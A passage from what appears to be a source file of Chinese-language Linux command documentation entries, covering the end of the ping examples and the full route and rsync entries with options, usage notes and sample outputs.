2 packets transmitted, 2 received, 0% packet loss, time 1001ms
rtt min/avg/max/mdev = 0.823/0.884/0.945/0.061 ms
```

局域网内 time 通常不到 1 毫秒，ttl=64 说明对方初始 TTL 就是 64、中间没有经过路由器。

**拉长发包间隔**

用 -i 2 把间隔设为两秒，降低对网络的持续压力。

```bash
ping -c 3 -i 2 10.0.0.1
```

输出：

```
PING 10.0.0.1 (10.0.0.1) 56(84) bytes of data.
64 bytes from 10.0.0.1: icmp_seq=1 ttl=63 time=5.12 ms
64 bytes from 10.0.0.1: icmp_seq=2 ttl=63 time=4.87 ms
64 bytes from 10.0.0.1: icmp_seq=3 ttl=63 time=5.03 ms

--- 10.0.0.1 ping statistics ---
3 packets transmitted, 3 received, 0% packet loss, time 4008ms
rtt min/avg/max/mdev = 4.870/5.007/5.120/0.103 ms
```

注意整次测试历时约 4 秒，因为前两个包之间隔了两秒。

**限制总运行时间**

用 -w 设定 5 秒的截止时间，到点无论发多少包都退出。

```bash
ping -w 5 192.168.1.254
```

输出：

```
PING 192.168.1.254 (192.168.1.254) 56(84) bytes of data.
64 bytes from 192.168.1.254: icmp_seq=1 ttl=64 time=1.02 ms
64 bytes from 192.168.1.254: icmp_seq=2 ttl=64 time=1.10 ms
64 bytes from 192.168.1.254: icmp_seq=3 ttl=64 time=0.98 ms
64 bytes from 192.168.1.254: icmp_seq=4 ttl=64 time=1.05 ms

--- 192.168.1.254 ping statistics ---
5 packets transmitted, 4 received, 20% packet loss, time 4012ms
rtt min/avg/max/mdev = 0.980/1.037/1.100/0.045 ms
```

这里发了 5 个包只回来 4 个，丢包率显示 20%，说明第 5 个包发出后还没等到应答就被截止时间叫停了。

**设置等待应答的超时**

用 -W 1 把单个包的等待时间限制在 1 秒，加快对无响应主机的判断。

```bash
ping -c 3 -W 1 203.0.113.99
```

输出：

```
PING 203.0.113.99 (203.0.113.99) 56(84) bytes of data.

--- 203.0.113.99 ping statistics ---
3 packets transmitted, 0 received, 100% packet loss, time 2045ms
```

一个应答都没有，丢包率 100%，可能是主机关机、链路不通，或中间防火墙丢弃了 ICMP 报文。

**调整数据包大小**

用 -s 1472 发送大包，验证链路能否承载接近以太网 MTU 的报文。

```bash
ping -c 2 -s 1472 192.168.1.1
```

输出：

```
PING 192.168.1.1 (192.168.1.1) 1472(1500) bytes of data.
1480 bytes from 192.168.1.1: icmp_seq=1 ttl=64 time=1.23 ms
1480 bytes from 192.168.1.1: icmp_seq=2 ttl=64 time=1.31 ms

--- 192.168.1.1 ping statistics ---
2 packets transmitted, 2 received, 0% packet loss, time 1002ms
rtt min/avg/max/mdev = 1.230/1.270/1.310/0.040 ms
```

1472 字节数据加上 8 字节 ICMP 头和 20 字节 IP 头正好是 1500 字节，若链路 MTU 更小，这样的包就会因无法分片而丢失。

**只输出统计摘要**

用 -q 让输出安静下来，只看开头和结尾，便于脚本提取丢包率。

```bash
ping -c 5 -q 8.8.8.8
```

输出：

```
PING 8.8.8.8 (8.8.8.8) 56(84) bytes of data.

--- 8.8.8.8 ping statistics ---
5 packets transmitted, 5 received, 0% packet loss, time 4006ms
rtt min/avg/max/mdev = 14.200/15.100/16.300/0.780 ms
```

中间的回显行被省略，适合只关心结果的自动化场景。

**不解析主机名**

用 -n 只显示数字地址，避免反向 DNS 带来的延迟和干扰。

```bash
ping -c 2 -n 8.8.8.8
```

输出：

```
PING 8.8.8.8 (8.8.8.8) 56(84) bytes of data.
64 bytes from 8.8.8.8: icmp_seq=1 ttl=117 time=14.5 ms
64 bytes from 8.8.8.8: icmp_seq=2 ttl=117 time=15.1 ms

--- 8.8.8.8 ping statistics ---
2 packets transmitted, 2 received, 0% packet loss, time 1001ms
rtt min/avg/max/mdev = 14.500/14.800/15.100/0.300 ms
```

若不加 -n，回显行里的来源可能显示为主机名而不是 IP。

**洪泛模式快速探测丢包**

用 -f 高速发包，每丢一个包打印一个点，密集反映链路质量。

```bash
sudo ping -f -c 100 192.168.1.1
```

输出：

```
PING 192.168.1.1 (192.168.1.1) 56(84) bytes of data.
....................

--- 192.168.1.1 ping statistics ---
100 packets transmitted, 80 received, 20% packet loss, time 1015ms
rtt min/avg/max/mdev = 0.900/1.050/1.400/0.120 ms
```

输出中的点代表丢包，正常时每秒会刷出大量退格符把收到的应答"擦掉"。要注意洪泛模式流量极大，可能造成网络拥塞甚至被视作攻击，仅在受控环境谨慎使用，且通常需要 root 权限。

**给每行加时间戳**

用 -D 在每行前打印 UNIX 时间戳，便于和其他日志按时间对齐。

```bash
ping -c 2 -D 192.168.1.1
```

输出：

```
PING 192.168.1.1 (192.168.1.1) 56(84) bytes of data.
[1700000000.123456] 64 bytes from 192.168.1.1: icmp_seq=1 ttl=64 time=0.85 ms
[1700000000.123789] 64 bytes from 192.168.1.1: icmp_seq=2 ttl=64 time=0.91 ms

--- 192.168.1.1 ping statistics ---
2 packets transmitted, 2 received, 0% packet loss, time 1001ms
rtt min/avg/max/mdev = 0.850/0.880/0.910/0.030 ms
```

方括号里是从 UNIX 纪元起的秒数和小数部分，精确到微秒。

**强制使用 IPv4**

域名同时有 IPv4 和 IPv6 记录时，用 -4 确保走 IPv4。

```bash
ping -4 -c 2 www.example.com
```

输出：

```
PING www.example.com (93.184.216.34) 56(84) bytes of data.
64 bytes from 93.184.216.34: icmp_seq=1 ttl=56 time=11.2 ms
64 bytes from 93.184.216.34: icmp_seq=2 ttl=56 time=10.7 ms

--- www.example.com ping statistics ---
2 packets transmitted, 2 received, 0% packet loss, time 1001ms
rtt min/avg/max/mdev = 10.700/10.950/11.200/0.250 ms
```

**强制使用 IPv6**

用 -6 测试目标的 IPv6 连通性。

```bash
ping -6 -c 2 ipv6.google.com
```

输出：

```
PING ipv6.google.com(2404:6800:4005:80c::200e (2404:6800:4005:80c::200e)) 56 data bytes
64 bytes from 2404:6800:4005:80c::200e: icmp_seq=1 ttl=117 time=8.34 ms
64 bytes from 2404:6800:4005:80c::200e: icmp_seq=2 ttl=117 time=8.91 ms

--- ipv6.google.com ping statistics ---
2 packets transmitted, 2 received, 0% packet loss, time 1001ms
rtt min/avg/max/mdev = 8.340/8.625/8.910/0.285 ms
```

只有本机和目标都支持 IPv6 时才会成功，否则会报地址不可达。

**设置 TTL 值**

用 -t 64 指定报文的初始生存时间。

```bash
ping -c 2 -t 16 8.8.8.8
```

输出：

```
PING 8.8.8.8 (8.8.8.8) 56(84) bytes of data.
64 bytes from 8.8.8.8: icmp_seq=1 ttl=55 time=14.1 ms
64 bytes from 8.8.8.8: icmp_seq=2 ttl=55 time=14.6 ms

--- 8.8.8.8 ping statistics ---
2 packets transmitted, 2 received, 0% packet loss, time 1001ms
rtt min/avg/max/mdev = 14.100/14.350/14.600/0.250 ms
```

这里初始 TTL 设为 16，但收到的却是 55，说明对端回包时重新使用了自己的初始 TTL，回程 TTL 和去程无关。

**记录路由路径**

用 -R 让沿途路由器把地址写入报文，返回时打印出来。

```bash
ping -c 1 -R 192.168.1.1
```

输出：

```
PING 192.168.1.1 (192.168.1.1) 56(84) bytes of data.
64 bytes from 192.168.1.1: icmp_seq=1 ttl=64 time=0.95 ms
RR:      192.168.1.1
         192.168.1.1

--- 192.168.1.1 ping statistics ---
1 packets transmitted, 1 received, 0% packet loss, time 0ms
rtt min/avg/max/mdev = 0.950/0.950/0.950/0.000 ms
```

RR 行列出记录到的路由器地址，由于报文空间有限，只能在去程和回程各记录少数几跳，仅 IPv4 有效。

**填充特定字节模式**

用 -p ff 把数据区填满 0xff，排查与数据内容相关的故障。

```bash
ping -c 2 -p ff 192.168.1.1
```

输出：

```
PING 192.168.1.1 (192.168.1.1) 56(84) bytes of data.
64 bytes from 192.168.1.1: icmp_seq=1 ttl=64 time=0.88 ms
64 bytes from 192.168.1.1: icmp_seq=2 ttl=64 time=0.93 ms

--- 192.168.1.1 ping statistics ---
2 packets transmitted, 2 received, 0% packet loss, time 1001ms
rtt min/avg/max/mdev = 0.880/0.905/0.930/0.025 ms
```

输出外观和普通 ping 一样，区别在于实际发出的载荷内容被替换成了指定字节。

**指定源地址或网卡**

多网卡主机上用 -I 强制从指定网卡发包。

```bash
ping -c 2 -I eth0 8.8.8.8
```

输出：

```
PING 8.8.8.8 (8.8.8.8) from 192.168.1.100 eth0: 56(84) bytes of data.
64 bytes from 8.8.8.8: icmp_seq=1 ttl=117 time=13.8 ms
64 bytes from 8.8.8.8: icmp_seq=2 ttl=117 time=14.2 ms

--- 8.8.8.8 ping statistics ---
2 packets transmitted, 2 received, 0% packet loss, time 1001ms
rtt min/avg/max/mdev = 13.800/14.000/14.200/0.200 ms
```

首行会显示源地址和接口名，便于确认流量确实从预定出口发出。

**设置服务类型标记**

用 -Q 给报文打上 DSCP 标记，验证 QoS 策略。

```bash
ping -c 2 -Q 0x28 192.168.1.1
```

输出：

```
PING 192.168.1.1 (192.168.1.1) 56(84) bytes of data.
64 bytes from 192.168.1.1: icmp_seq=1 ttl=64 time=0.91 ms
64 bytes from 192.168.1.1: icmp_seq=2 ttl=64 time=0.96 ms

--- 192.168.1.1 ping statistics ---
2 packets transmitted, 2 received, 0% packet loss, time 1001ms
rtt min/avg/max/mdev = 0.910/0.935/0.960/0.025 ms
```

输出本身看不出标记，需要配合抓包或网络设备的统计来确认 DSCP 值是否被正确携带和处理。''',
  ),
  LinuxCommand(
    name: 'route',
    category: CategoryId.network,
    function: '显示和操作内核路由表',
    basicUsage: '''```bash
route [-选项]
route add|del [-net|-host] 目标 [netmask 掩码] [gw 网关] [metric 值] [[dev] 接口]
```

route 用来查看和修改内核的路由表。路由表决定了数据包要去往某个目标时该走哪条路径，是网络连通性的核心依据。不带任何参数运行 route 时，它会列出当前的路由表，包括目标网络、网关、掩码、标志、度量值以及从哪个接口发出，默认会尝试把地址解析成主机名，因此看起来更"人类友好"，但解析 DNS 可能让输出慢一些。

它的另一类用法是加 add 或 del 来增删路由。add 用来添加一条静态路由，del 用来删除。目标可以是网络也可以是单台主机，分别用 -net 和 -host 指定；netmask 给出目标网络的子网掩码，gw 指定数据包要经过的网关，metric 设置路由的度量值，dev 或简写的接口名指定从哪个网卡出去。默认路由用关键字 default 表示，也就是当没有其他更具体的路由匹配时采用的出口，日常配置上网第一件事往往就是设置默认网关。

使用中有几个要点。网关地址必须是本机已经能够直接到达的，通常需要先有一条到网关所在网段的路由，否则添加会失败。删除路由时参数要和路由表中的条目一致，尤其是掩码，因为内核采用无类别寻址，掩码写错就删不掉目标那条。加上 -n 可以跳过域名解析直接显示数字地址，排查域名解析相关的问题时更清楚。

修改路由属于特权操作，需要管理员权限，而且改动同样是临时的，系统或网络服务重启后就会消失，永久路由要写进网络配置文件。随着内核引入 netlink 接口，route 的功能已经被 ip route 覆盖，但在很多旧脚本和文档中仍然常见。需要查看 IPv6 路由时用 -6 指定地址族。''',
    options: '''- `-n`：以数字形式显示地址，不尝试解析成主机名。当怀疑是 DNS 解析导致路由表显示异常，或者想让输出更快更精确时，这个选项很有用。

- `-e`：用 netstat 风格的格式显示路由表，输出更详细，会多出 MSS、Window、irtt 等列；写两次 -ee 会生成包含全部参数的超长行。

- `-v`：详细模式，输出更多说明信息，排障时帮助理解命令在做什么。

- `-F`：操作内核的 FIB（转发信息库）路由表，这是默认行为，通常不用显式给出。

- `-C`：操作内核的路由缓存。需要注意，Linux 3.6 之后内核已不再提供路由缓存，这个选项在现代系统上基本没有实际作用。

- `-A <协议族>`：使用指定的地址族，例如 inet 表示 IPv4；可用 route --help 查看完整列表。

- `-4`：`-A inet` 的别名，表示 IPv4 地址族。

- `-6`：`-A inet6` 的别名，表示 IPv6 地址族，查看或添加 IPv6 路由时使用。

- `add`：添加一条新路由。

- `del`：删除一条已有路由。

- `Target`：目标网络或目标主机，可以是地址，也可以是符号形式的服务名或主机名；还可以用 /前缀长度 的写法代替 netmask 选项。

- `-net`：指明 Target 是一个网络。

- `-host`：指明 Target 是一台主机。

- `netmask Nm`：添加网络路由时使用的子网掩码，用来界定目标网络的范围。

- `gw GW`：指定数据包经过的网关地址。指定的网关必须先可达，通常意味着要事先设置到网关的路由；如果写成本机某个接口的地址，内核会据此判断该从哪个接口发出，这是一种兼容旧行为的做法。

- `metric N`：设置路由表中的 metric 字段，供路由守护进程使用。未指定时 IPv6 默认是 1，IPv4 默认是 0；建议总是显式给出，因为默认值和 iproute2 的规则不同。

- `mss M`：把该路由的 MTU 设为 M 字节。注意当前实现实际上并不能真正设置 TCP 的 MSS，只能设置 MTU。

- `window W`：设置经该路由连接的 TCP 窗口大小为 W 字节，通常只在 AX.25 网络或不能处理背靠背帧的驱动上使用。

- `irtt I`：设置经该路由连接的 TCP 初始往返时间为 I 毫秒，范围 1 到 12000，通常也只用于 AX.25 网络；省略时采用 RFC 1122 的默认值 300 毫秒。

- `reject`：安装一条阻塞路由，使针对该目标的路由查找直接失败。常用于在使用默认路由之前屏蔽掉某些网段，它不是防火墙功能。

- `mod`、`dyn`、`reinstate`：安装动态路由或被修改过的路由，这些标志主要用于诊断，通常由路由守护进程设置。

- `dev If`（或简写为接口名）：强制把路由关联到指定设备，否则内核会自行判断该用哪个接口。普通网络中大多不需要，但如果 If 是命令行的最后一个参数，dev 这个词可以省略。

- `-V`、`--version`：显示版本信息并退出。

- `-h`、`--help`：显示帮助信息，包括完整的地址族列表。''',
    examples: '''**查看当前路由表**

不带参数运行，列出内核路由表，默认会尝试把地址解析成主机名。

```bash
route
```

输出（典型）：

```
Kernel IP routing table
Destination     Gateway         Genmask         Flags Metric Ref    Use Iface
default         gateway         0.0.0.0         UG    100    0        0 enp0s3
10.0.2.0        0.0.0.0         255.255.255.0   U     100    0        0 enp0s3
link-local      0.0.0.0         255.255.0.0     1000   0        0 enp0s3
```

这里 Gateway 一列显示的是解析出的名字 gateway，link-local 是 169.254.0.0/16 的符号名；加 -n 就能看到对应的数字地址。

**以数字形式查看路由表**

-n 跳过 DNS 解析，直接显示 IP 地址，输出快且精确，是最常用的查看方式。

```bash
route -n
```

输出（典型）：

```
Kernel IP routing table
Destination     Gateway         Genmask         Flags Metric Ref    Use Iface
0.0.0.0         10.0.2.2        0.0.0.0         UG    100    0        0 enp0s3
10.0.2.0        0.0.0.0         255.255.255.0   U     100    0        0 enp0s3
169.254.0.0     0.0.0.0         255.255.0.0     U     1000   0        0 enp0s3
```

逐字段解释：

- `Destination` 是目标网络或目标主机地址，`0.0.0.0` 表示默认路由，也就是匹配所有未被其他条目覆盖的目标。
- `Gateway` 是网关地址，`0.0.0.0` 或 `*` 表示不需要网关、目标就在直连网络里；这里默认路由的网关是 10.0.2.2。
- `Genmask` 是目标网络使用的子网掩码，`255.255.255.255` 表示目标是一台主机，`0.0.0.0` 表示默认路由。
- `Flags` 是路由标志的组合。`U` 表示路由是启用状态，`G` 表示要经过网关，`H` 表示目标是单台主机，`M` 表示路由被路由守护进程或重定向修改过；此外还有 `D` 表示由守护进程或重定向动态安装、`A` 表示由 addrconf 安装、`!` 表示这是一条拒绝路由。第一行的 UG 就是"已启用且经过网关"。
- `Metric` 是到目标的"距离"，通常按跳数计算，数值越小优先级越高。
- `Ref` 是该路由被引用的次数，Linux 内核中并未使用这一列，所以常见值为 0。
- `Use` 是该路由被查找的次数，配合 -F 表示缓存未命中次数，配合 -C 表示缓存命中次数。
- `Iface` 是发送该路由数据包的网络接口，这里是 enp0s3。

**用 netstat 格式查看路由表**

-e 换用 netstat 风格的格式，信息更丰富。

```bash
route -e
```

输出除了常规列之外，还会出现 MSS、Window 和 irtt 三列，分别表示该路由的默认 TCP 最大报文段大小、默认窗口大小和初始往返时间。注意 -e 输出里各列含义与 netstat -r 一致。

**查看详细模式**

-v 输出更详细的处理过程信息。

```bash
route -v -n
```

输出与 route -n 基本相同，但在遇到未配置的地址族等情况时会附带额外的说明文字，便于诊断。

**添加默认网关**

这是让主机能访问外部网络的关键一步。

```bash
sudo route add default gw 192.168.1.1
```

这条命令把所有无匹配路由的流量交给网关 192.168.1.1。执行前要确保这个网关地址本机可达，通常在同一个直连网段里；添加后用 route -n 确认第一行目标为 0.0.0.0、Gateway 为 192.168.1.1。

**删除默认路由**

要更换上网出口时，先删掉旧的默认路由。

```bash
sudo route del default
```

执行后 route -n 中目标为 0.0.0.0 的那一行应消失。系统上一般只应有一条默认路由，添加新网关前先删除旧的，否则会因重复而报错。

**添加一条到指定网段的静态路由**

去往某个内网网段需要经过特定路由器时，用 -net 加 netmask 的方式添加。

```bash
sudo route add -net 192.56.76.0 netmask 255.255.255.0 gw 192.168.1.254 dev enp0s3
```

这条命令让去往 192.56.76.0/24 的数据包通过网关 192.168.1.254 从 enp0s3 发出。dev 这个词在接口名位于最后时可以省略，写成 `... gw 192.168.1.254 enp0s3` 效果相同。

**删除一条网段路由**

删除时要提供与添加时一致的目标和掩码。

```bash
sudo route del -net 192.56.76.0 netmask 255.255.255.0
```

由于内核使用无类别寻址，掩码必须和 route -n 中看到的一致，否则删不掉。删除后用 route -n 核对结果。

**添加到单台主机的路由**

针对某台特定主机指定路径时用 -host，掩码会自动按 255.255.255.255 处理。

```bash
sudo route add -host 10.10.10.5 gw 192.168.1.254
```

这条让去往 10.10.10.5 这一台主机的数据包走指定网关。查看时该条目的 Flags 中会出现 H 标志，Genmask 显示 255.255.255.255。

**添加一条拒绝路由**

想屏蔽对某个网段的访问时，可以用 reject 让路由查找直接失败。

```bash
sudo route add -net 10.0.0.0 netmask 255.0.0.0 reject
```

执行后目标为 10.0.0.0/8 的条目 Flags 中出现 `!`，访问该网段的请求会被直接拒绝。这常用于在使用默认路由前屏蔽掉本不该走默认出口的私有网段，它不是防火墙，只是让路由查找失败。

**指定路由的 metric 值**

当存在多条到达同一目标的路径时，metric 决定优先级。

```bash
sudo route add -net 172.16.0.0 netmask 255.255.0.0 gw 192.168.1.1 metric 50 dev enp0s3
```

数值越小越优先。注意 IPv4 默认 metric 是 0、IPv6 默认是 1，和 iproute2 的默认规则不同，因此建议总是显式写出，避免不同工具之间的行为差异造成困惑。

**添加回环接口的路由**

这是系统初始化时的经典配置，把本地回环网段指向 lo 接口。

```bash
sudo route add -net 127.0.0.0 netmask 255.0.0.0 metric 1024 dev lo
```

这条让发往 127.0.0.0/8 的数据走本地回环接口。前提是 lo 接口已经用 ifconfig 正确启用，正常情况下系统早已自动配好，无需手工添加。

**添加 IPv6 路由**

用 -6 指定地址族后，可以添加 IPv6 网络的路由。

```bash
sudo route -6 add 2001:db8::/48 metric 1 dev enp0s3
```

这条为 2001:db8::/48 添加一条直接从 enp0s3 可达的 IPv6 路由，metric 为 1。查看 IPv6 路由同样用 route -6。

**明确从 FIB 读取路由**

-F 指定读取转发信息库，这是默认行为，写出来只是让意图更明确。

```bash
route -F -n
```

输出与普通 route -n 一致。在需要强调查看的是内核正式路由表而非缓存时，可以显式加上 -F。

**关于路由缓存的说明**

-C 原本用于查看内核路由缓存，但现代内核已经移除了这一机制。

```bash
route -C -n
```

在 Linux 3.6 之后的内核上，这条命令通常返回空结果或提示缓存不可用。了解到这一点，可以避免在排查问题时误以为路由缓存丢失。

**注意配置的临时性**

用 route 添加的路由只存在于当前内核，重启后会丢失。

```bash
sudo route add -net 192.168.5.0 netmask 255.255.255.0 gw 192.168.1.1
sudo systemctl restart NetworkManager
route -n
```

重启网络服务后，之前手工添加的那条路由就消失了。要永久保存静态路由，需要写进 /etc/network/interfaces、NetworkManager 配置或发行版提供的对应配置文件。

还需要了解的是，route 属于较早一代的网络工具集，内核引入 netlink 接口之后，它的功能已被 ip route 全面覆盖，官方也推荐改用 ip route 系列命令。不过 route 语法直观、在大量旧脚本和文档中仍然随处可见，掌握它依旧有实际意义。''',
  ),
  LinuxCommand(
    name: 'rsync',
    category: CategoryId.network,
    function: '本地与远程之间高效增量同步文件和目录',
    basicUsage: '''```bash
rsync [选项] 源... 目标
rsync [选项] [user@]host:源... 目标
rsync [选项] 源... [user@]host:目标
```

rsync 是一个用于文件同步和复制的工具，最出名的能力是增量传输：它先比较两端文件的大小和修改时间，只有确实不同的文件才会被传输；对于内容只有小部分改动的大文件，它还能把差异部分拆出来只传改动块，而不是重传整个文件。因此首次同步之后再做同步，往往只花很少的时间和带宽，非常适合定时备份、镜像站点和目录镜像。

源和目标的写法都很灵活。本地路径直接写即可；远程路径用 `[user@]host:路径` 的单冒号形式，表示通过远程 shell（通常是 ssh）连接并在两端各启动一个 rsync 进程来协作；也可以用 `host::模块` 的双冒号形式或 rsync:// URL 直接连接 rsync 守护进程，后者由服务端的模块配置决定可访问范围。这意味着 rsync 既能做本地复制，也能把本地推到远端、从远端拉到本地，但不支持在两个不同的远程主机之间直接同步。远程同步时两端都必须安装 rsync，底层传输默认走 ssh，也可以用 -e 指定其他远程 shell 程序。

理解尾斜杠是正确使用 rsync 的关键。源路径写成 `src/`，表示复制目录里面的内容；写成 `src`，表示复制这个目录本身。例如 `rsync -a src/ dest` 会把 src 里的内容直接放到 dest 下面，而 `rsync -a src dest` 会在 dest 下面创建一个 src 目录再把内容放进去。目标路径加不加斜杠通常没有区别，但源路径的斜杠会改变结果目录结构，做镜像时务必先想清楚。

默认 rsync 是安静的，加上 -v 才会列出传输了哪些文件，加上 --progress 还能看到每个文件的实时进度。-a 归档模式是最常用的开关，它一次性打开递归复制并保留符号链接、权限、修改时间、属组和属主、设备与特殊文件，等于 -rlptgoD；但它并不包含硬链接 -H、ACL -A、扩展属性 -X，需要时得单独加。同步前强烈建议先用 -n 预演一遍，加上 -v 看清楚到底会传哪些文件、会删哪些文件，确认无误后再去掉 -n 真正执行。

删除类选项要格外谨慎。--delete 会让目标端删除源端已经不存在的文件，从而让两端严格一致，这是镜像场景的强大功能，但一旦源路径写错或源端刚好缺了文件，就会造成目标端数据丢失。正确做法是先用 -n --delete 预演，确认删除列表符合预期，必要时配合 --exclude 保护重要目录。类似地，--exclude 和 --include 可以按模式过滤文件，规则按出现顺序匹配，先匹配的规则生效，因此通常把 include 写在 exclude 前面。''',
    options: '''- `-a, --archive`：归档模式，等价于 -rlptgoD，即递归复制并保留符号链接、权限、修改时间、属组、属主、设备文件和特殊文件。它不包含 -H、-A、-X，需要保留硬链接、ACL 或扩展属性时要另外加上。注意使用 --files-from 时 -a 不再隐含 -r。

- `-v, --verbose`：增加输出详细程度。默认 rsync 静默；-v 显示传输的文件列表和简要统计，-vv 还会列出被跳过的文件，更多 v 主要用于调试。

- `-z, --compress`：在传输过程中压缩文件数据。配合 -a 使用非常常见，对文本和日志效果好，对已经压缩过的图片、压缩包收益很小。

- `-r, --recursive`：递归复制目录，把目录及子目录、文件一并同步。

- `-l, --links`：把符号链接复制为符号链接，而不是复制其指向的文件内容。

- `-p, --perms`：保留文件权限位。做镜像时需要目标端权限与源端一致。

- `-t, --times`：保留修改时间。这个选项很重要，因为 rsync 判断文件是否需要更新默认依赖大小和修改时间，不用它的话增量优化会失效，每次都要重新传输。

- `-g, --group`：保留文件所属组。

- `-o, --owner`：保留文件所有者，通常要求接收端以超级用户运行，普通用户使用时会忽略属主信息。

- `-D`：等价于同时启用 --devices 和 --specials，分别保留字符/块设备文件和特殊文件（如命名套接字、FIFO），一般也需要相应权限。

- `-H, --hard-links`：保留硬链接关系，让目标端原本互为硬链接的文件仍然共享同一个 inode。不在 -a 的范围内，需要时单独加。

- `-A, --acls`：保留 ACL，并隐含启用 --perms。文件系统和目标端必须支持 ACL 才能完整保留。

- `-X, --xattrs`：保留扩展属性，例如 SELinux 标签、capabilities 等。同样需要两端文件系统支持。

- `--delete`：删除目标目录中源端已经不存在的文件，使两端严格一致。功能强大但风险高，务必先用 -n --delete 预演，确认删除列表符合预期；它还有 --delete-before、--delete-during、--delete-delay、--delete-after 等变体控制删除时机。

- `--exclude=PATTERN`：排除匹配指定模式的文件或目录，使其不参与同步。可多次使用，模式支持通配符；规则按出现顺序匹配，先匹配者生效。

- `--include=PATTERN`：不排除匹配指定模式的文件，通常用来覆盖后面的 --exclude 规则，例如先 include 某个子目录再 exclude 整个目录。

- `-n, --dry-run`：预演模式，只显示会执行什么操作而不做任何实际更改。上线前用它配合 -v 确认文件列表和删除列表是最稳妥的习惯。

- `--checksum, -c`：改用校验和来判断文件是否需要传输，而不是默认的大小加修改时间。对大小相同但内容不同的文件更准确，代价是两端都要读取整个文件计算校验和，磁盘 I/O 会明显增加。它与传输完成后 rsync 自动做的整文件校验不是一回事。

- `--partial`：传输中断时保留已传完的部分文件，而不是删掉临时文件。下次同步可以从中断处继续，配合大文件尤其有用。

- `-P`：等价于 `--partial --progress`，既保留部分传输文件又显示进度，是断点续传场景的常用写法。

- `--bwlimit=RATE`：限制 socket 的 I/O 带宽，用于避免同步占满网络，例如在业务高峰期为其他服务让路。

- `--progress`：显示每个文件的传输进度，包括已传字节、百分比、速率、剩余时间和传输序号信息。

- `-e, --rsh=COMMAND`：指定使用的远程 shell 程序，默认是 ssh。远程 sshd 不在默认端口时可以写成 -e \u0027ssh -p 2222\u0027，也可能用于指定其他传输程序。

- `-q, --quiet`：抑制非错误消息，适合 cron 等安静运行的场景；但与 -v 冲突。

- `-u, --update`：如果接收端的文件比源文件更新，则跳过不覆盖，避免把新文件改回旧版本。

- `-b, --backup`：覆盖或删除目标端已有文件前先做备份，备份名由 --suffix 指定（默认 ~），也可用 --backup-dir 指定单独目录。

- `-R, --relative`：使用命令行中给出的完整相对路径，在目标端保留中间的目录结构，而不是只同步最后的文件名。

- `-W, --whole-file`：整文件复制，不使用增量传输算法。在本地磁盘之间复制时 rsync 默认就整文件复制，因为比较块的开销反而更大。

- `-x, --one-file-system`：不跨越文件系统边界，避免把挂载进来的其他分区一起同步进去。

- `-h, --human-readable`：以人类可读的格式输出数字，例如 K、M、G。注意单独使用 -h 时 rsync 显示帮助，只有与其他选项合用时才表示人类可读。

- `--stats`：输出详细的传输统计信息，包括文件数量、总字节数和各类文件计数，便于事后核对。

- `-i, --itemize-changes`：用简洁的编码逐行显示每个文件的变化类型，适合精确了解哪些属性被更新。

- `-f, --filter=RULE`：指定过滤规则，比 exclude/include 更通用，可以对不同方向的文件设置不同规则。

- `--files-from=FILE`：从指定文件读取要同步的文件列表，配合 -r 或 -a 使用；此时 -a 不隐含递归，需要显式加 -r。

- `--existing`：只更新目标端已经存在的文件，不创建接收端不存在的新文件。

- `--ignore-existing`：跳过目标端已有的文件，只传新文件。

- `--size-only`：只按文件大小判断是否更新，忽略修改时间。适合时间戳不可靠但大小可信的场景。

- `--ignore-times`：不依赖大小和时间检查，把所有文件都重新传输，用于强制刷新。

- `--exclude-from=FILE`：从文件读取排除规则列表，规则较多时比写多个 --exclude 更清晰。

- `--include-from=FILE`：从文件读取包含规则列表，与 --exclude-from 搭配使用。

- `--max-size=SIZE` / `--min-size=SIZE`：只传输不超过或不小于指定大小的文件，用于按体积筛选。

- `--backup-dir=DIR`：把备份文件放到指定目录，常配合 --delete 使用，以便恢复被误删的文件。

- `--suffix=SUFFIX`：指定备份文件的后缀，默认是一个波浪号。

- `--port=PORT`：连接 rsync 守护进程时指定端口，默认 873。

- `--password-file=FILE`：从文件读取守护进程的认证密码，便于脚本中免交互认证；该文件权限应设为 600。

- `--list-only`：只列出源端文件而不传输。只给一个源参数且不给目标时，rsync 默认也会列出文件。

- `-m, --prune-empty-dirs`：过滤后删除目标端的空目录，避免留下大量空目录。

- `-B, --block-size=SIZE`：指定增量校验使用的块大小，通常不用调整，特殊场景才需要。

- `--numeric-ids`：传输属主和属组时用数字 ID 而不是名称映射，适合两端用户名不一致的环境。

- `--omit-dir-times`：不保留目录的修改时间，可避免每次同步都更新目标端所有目录时间戳。''',
    examples: '''**把本地目录同步到远程主机并查看进度**

最经典的用法，用 -a 保留属性、-v 列出文件、-z 压缩传输、--progress 显示进度。

```bash
rsync -avz --progress project/ alice@192.168.1.10:/home/alice/project/
```

输出：

```
sending incremental file list
project/
project/main.c
          2,048 100%    2.00MB/s    0:00:00 (xfr#1, to-chk=2/4)
project/README.md
            532 100%  519.53KB/s    0:00:00 (xfr#2, to-chk=1/4)
project/src/util.c
         15,360 100%    3.66MB/s    0:00:00 (xfr#3, to-chk=0/4)

sent 3,418,432 bytes  received 78 bytes  1.37Mbytes/sec
total size is 3,414,300  speedup is 1.00
```

逐字段解释：`sending incremental file list` 表示开始发送需要同步的文件清单；接下来几行是文件列表，包含目录本身和三个文件；每个文件下面的进度行依次是已传输字节数（如 2,048）、完成百分比、当前速率、预计剩余时间，括号里 xfr#1 是本次会话中的传输序号，to-chk=2/4 表示还有 2 个文件待检查、总共 4 个对象。`sent 3,418,432 bytes` 是实际发出的字节数（含协议开销），`received 78 bytes` 是从对端收到的字节数，`1.37Mbytes/sec` 是综合两者算出的平均速率。`total size is 3,414,300` 是同步文件的总大小，`speedup is 1.00` 是加速比，等于总大小除以实际传输总量；这里接近 1 说明压缩没有带来收益（这些文件本来就小或不可压缩），若传大文本文件该值会明显大于 1。

**从远程主机拉取文件到本地**

把远程写在源位置即可下载，用法与上传对称。

```bash
rsync -avz alice@192.168.1.10:/var/log/app.log ./backup/
```

输出：

```
receiving incremental file list
app.log

sent 43 bytes  received 1,024,008 bytes  204.81Kbytes/sec
total size is 1,023,744  speedup is 1.00
```

`receiving incremental file list` 表明本机是接收方；`sent 43 bytes` 只是一些协议控制信息，`received 1,024,008 bytes` 才是真正收到的文件数据。目录 ./backup/ 必须已经存在，否则 rsync 会报错。

**先预演再真正同步**

用 -n 看清楚会做什么，确认无误后再执行，这是最安全的工作习惯。

```bash
rsync -avn --delete project/ alice@host:/home/alice/project/
```

输出（节选）：

```
sending incremental file list
deleting obsolete.tmp
main.c

sent 128 bytes  received 24 bytes  304.00 bytes/sec
total size is 15,360  speedup is 101.06
```

